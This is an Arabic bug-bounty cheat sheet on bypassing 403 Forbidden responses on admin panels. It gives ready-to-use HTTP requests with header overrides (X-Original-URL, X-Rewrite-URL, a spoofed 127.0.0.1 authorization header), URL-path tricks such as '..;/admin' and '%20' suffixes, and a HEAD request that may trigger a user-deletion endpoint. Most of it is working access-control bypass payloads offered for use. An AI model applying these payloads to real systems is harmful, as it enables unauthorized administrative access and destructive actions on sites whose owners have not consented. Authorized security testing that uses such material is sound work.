# 🔄 تجاوز صلاحيات الدوال عبر تبديل Verbs والترويسات

> **المرحلة**: 04.2 | **الخطورة**: High / Critical | **متوسط المكافأة**: $1,500 - $5,000

---

## ⚡ تكنيكات التجاوز عند استلام 403 Forbidden
إذا أعاد السيرفر `403 Forbidden` عند طلب لوحة الإدارة `/admin`:

### 1. ترويسات إعادة التوجيه والمسار البديل
```http
GET / HTTP/1.1
Host: target.com
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Custom-IP-Authorization: 127.0.0.1
```

### 2. التلاعب بالمسار (Path Traversal in URL)
- `/admin` (403) -> جرب:
  - `/api/v1/users/..;/admin`
  - `/admin/`
  - `/admin/.`
  - `/admin%20`
  - `/ADMIN` (إذا كان السيرفر غير حساس لحالة الأحرف)

### 3. تبديل Verb إلى HEAD
- إذا كان `GET /admin/delete?user=1` ممنوعاً، أرسل:
```http
HEAD /admin/delete?user=1 HTTP/1.1
```
في بعض السيرفرات ينفذ الأمر بدون إرجاع محتوى!
